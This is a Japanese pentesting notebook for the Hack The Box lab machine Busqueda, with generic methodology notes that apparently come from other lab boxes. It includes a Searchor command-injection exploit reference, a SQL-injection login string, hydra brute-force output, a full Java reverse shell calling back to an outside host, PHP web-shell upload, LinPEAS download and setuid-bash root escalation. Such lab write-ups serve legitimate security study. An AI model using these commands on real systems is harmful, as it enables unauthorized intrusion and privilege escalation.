# Machine - Busqueda

　Step0：

　　ターゲットドメインの確定->busqueda.htb, searcher.paper

　Step1：

　　サブドメインの列挙 -> busqueda.paper, 
　　
　Step2：

　　エンドポイントの抽出

　Step3：

　　パラメータの抽出

　Step4：

　　スキャンの開始
　　
## port scan

全ポートスキャンした結果、80, 22が開いている。

下記にリダイレクトするため、/etc/hostsにsearcher.htbを追記する。
|_http-title: Did not follow redirect to http://searcher.htb/


```text
nmap -sV -sC -Pn -p- --min-rate 5000 -oN nmap.txt busqueda.htb
lqq(kali?kali)-[~/htb/busqueda]
mq$ cat nmap.txt
# Nmap 7.91 scan initiated Thu Aug 10 23:48:18 2023 as: nmap -sV -sC -Pn -p- --min-rate 5000 -oN nmap.txt busqueda.htb
Warning: 10.10.11.208 giving up on port because retransmission cap hit (10).
Nmap scan report for busqueda.htb (10.10.11.208)
Host is up (0.27s latency).
Not shown: 61793 filtered ports, 3740 closed ports
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.1 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 4f:e3:a6:67:a2:27:f9:11:8d:c3:0e:d7:73:a0:2c:28 (ECDSA)
|_  256 81:6e:78:76:6b:8a:ea:7d:1b:ab:d4:36:b7:f8:ec:c4 (ED25519)
80/tcp open  http    Apache httpd 2.4.52
|_http-server-header: Apache/2.4.52 (Ubuntu)
|_http-title: Did not follow redirect to http://searcher.htb/
Service Info: Host: searcher.htb; OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Thu Aug 10 23:52:11 2023 -- 1 IP address (1 host up) scanned in 232.79 seconds
```

## Access

### HTTPに繋いでみる。

engine, queryに対してXSSできないかいろいろ試したがダメだった。
[XSStrike]([s0md3v/XSStrike: Most advanced XSS scanner. (github.com)](https://github.com/s0md3v/XSStrike)) というXSSがあるかどうか調べるツールを使ってもダメだった。
 
http://searcher.htb/search?engine=PyPi&query=apple"

Searchor 2.4.0が動いている。

このソフトの脆弱性を調べると[POC-Searchor-2.4.2 Exploit]([jonnyzar/POC-Searchor-2.4.2: eval() Exploit POC for Searchor 2.4.2 and lower (github.com)](https://github.com/jonnyzar/POC-Searchor-2.4.2)) や [nikn0laty/Exploit-for-Searchor-2.4.0-Arbitrary-CMD-Injection: Reverse Shell Exploit for Searchor <= 2.4.2 (2.4.0) (github.com)](https://github.com/nikn0laty/Exploit-for-Searchor-2.4.0-Arbitrary-CMD-Injection)が見つかった。

[nikn0laty/Exploit-for-Searchor-2.4.0-Arbitrary-CMD-Injection: Reverse Shell Exploit for Searchor <= 2.4.2 (2.4.0) (github.com)](https://github.com/nikn0laty/Exploit-for-Searchor-2.4.0-Arbitrary-CMD-Injection) を使うと、リバースシェルが成立した。









### ブラウザにログインして、ログイン画面でSQL Injectionしてみる。
```text
username: admin '#
password: tekitou
```

### ブラウザにログインして、それっぽいID/PWで試し見る
#hydra で事前に用意したID/Passのそれぞれの組み合わせでログインできないかBruteForceで試す。

```
┌──(kali㉿kali)-[~/htb/markup]
└─$ hydra -L ids.txt -P pass.txt 10.129.95.225 http-post-form "/:username=^USER^&password=^PASS^:Wrong Credentials"
Hydra v9.1 (c) 2020 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2021-11-22 09:05:29
[DATA] max 16 tasks per 1 server, overall 16 tasks, 50 login tries (l:5/p:10), ~4 tries per task
[DATA] attacking http-post-form://10.129.95.225:80/:username=^USER^&password=^PASS^:Wrong Credentials
[80][http-post-form] host: 10.129.95.225   login: admin   password: password
1 of 1 target successfully completed, 1 valid password found
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2021-11-22 09:05:35

```

```text
admin:admin
guest:guest
user:user
root:root
administrator:password
```

[The top 10 most common passwords list 2021](https://cybernews.com/best-password-managers/most-common-passwords/) を試し見る。
```text
123456
123456789
qwerty
password
12345
qwerty123
1q2w3e
12345678
111111
1234567890
```

### ソフトバージョンをもとに、github等で脆弱性まとめがないか

### mfsconsole関連で攻撃方法がないか調べてみる。

## Foothold
### Reverse shellを試してみる。
ローカルマシン側で #netcat でリッスンさせる。
```text
//ローカルマシン
$ nc -lnvp 8000
```
[Reverse Shell Cheat Sheet](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md)  に色々な言語のReverse Shellがあるので、これをサーバ側で実行させる。


```text
String host="10.0.0.1";
int port=8000;
String cmd="/bin/bash";
Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();Socket s=new Socket(host,port);InputStream pi=p.getInputStream(),pe=p.getErrorStream(), si=s.getInputStream();OutputStream po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());while(pe.available()>0)so.write(pe.read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread.sleep(50);try {p.exitValue();break;}catch (Exception e){}};p.destroy();s.close();
```


### phpのリバースシェル
#PHP の #Reverseshell は
```/usr/share/webshells/php/php-reverse-shell.php```にあるファイルを使う。

上記ファイルのIP/portを自身のIPと適当なポートにして
アップロードする。

Attacker側でncを使ってリッスンしておいて、下記URLにアクセスして、
リバースシェルを取ることができる。
```http://10.129.41.80/uploads/php-reverse-shell.php```

### 使いやすいシェル

```
python3 -c'import pty;pty.spawn("/bin/bash")'
```

## 管理者権限を取得

### LinPEAS

権限昇格のための情報を収集する #LinPEAS [github](https://github.com/carlospolop/PEASS-ng/tree/master/linPEAS) を実行する。

strapiサーバにはDNSがないので、kaliローカルに置いたファイルをwgetしてもっていく。

```
kali $ wget https://github.com/carlospolop/PEASS-ng/releases/download/refs%2Fpull%2F260%2Fmerge/linpeas.sh

kali $ python3 -m http.server 8000

strapi@horizontall:/tmp$ wget http://10.10.14.3:8000/linpeas.sh
strapi@horizontall:/tmp$ chmod +x linpeas.sh
strapi@horizontall:/tmp$ ./linpeas.sh

```

```
# Output to file
./linpeas.sh -a > /dev/shm/linpeas.txt #Victim
less -r /dev/shm/linpeas.txt #Read with colors
```

### WinPEAS
#WinPEAS というツールをvictim上で実行すると、エスカレーションするための各種情報を表示することができる。
実行結果のうち、赤文字になっている箇所が脆弱性があり、権限昇格できる情報とのこと。

[WinPEASの実行ファイル](https://github.com/carlospolop/PEASS-ng/blob/master/winPEAS/winPEASexe/binaries/x64/Release/winPEASx64.exe)l

[WinPEASの詳細説明](https://book.hacktricks.xyz/windows/windows-local-privilege-escalation)


### viの権限昇格
[viの権限昇格を紹介しているサイト](https://gtfobins.github.io/gtfobins/vi/#sudo)がのっていて、それを実行すると良かった。
[GTFOBins](https://gtfobins.github.io/)というLinuxコマンドの権限バイパスをする手法がまとまっていた。

### bashのセットUIDビット

```
chmod u+s /usr/bin/bash
```

-pオプションをつけることで、bashの所有者rootとしてログインできる。
```victim
sau@pc:~$ bash -p
bash-5.0# 
```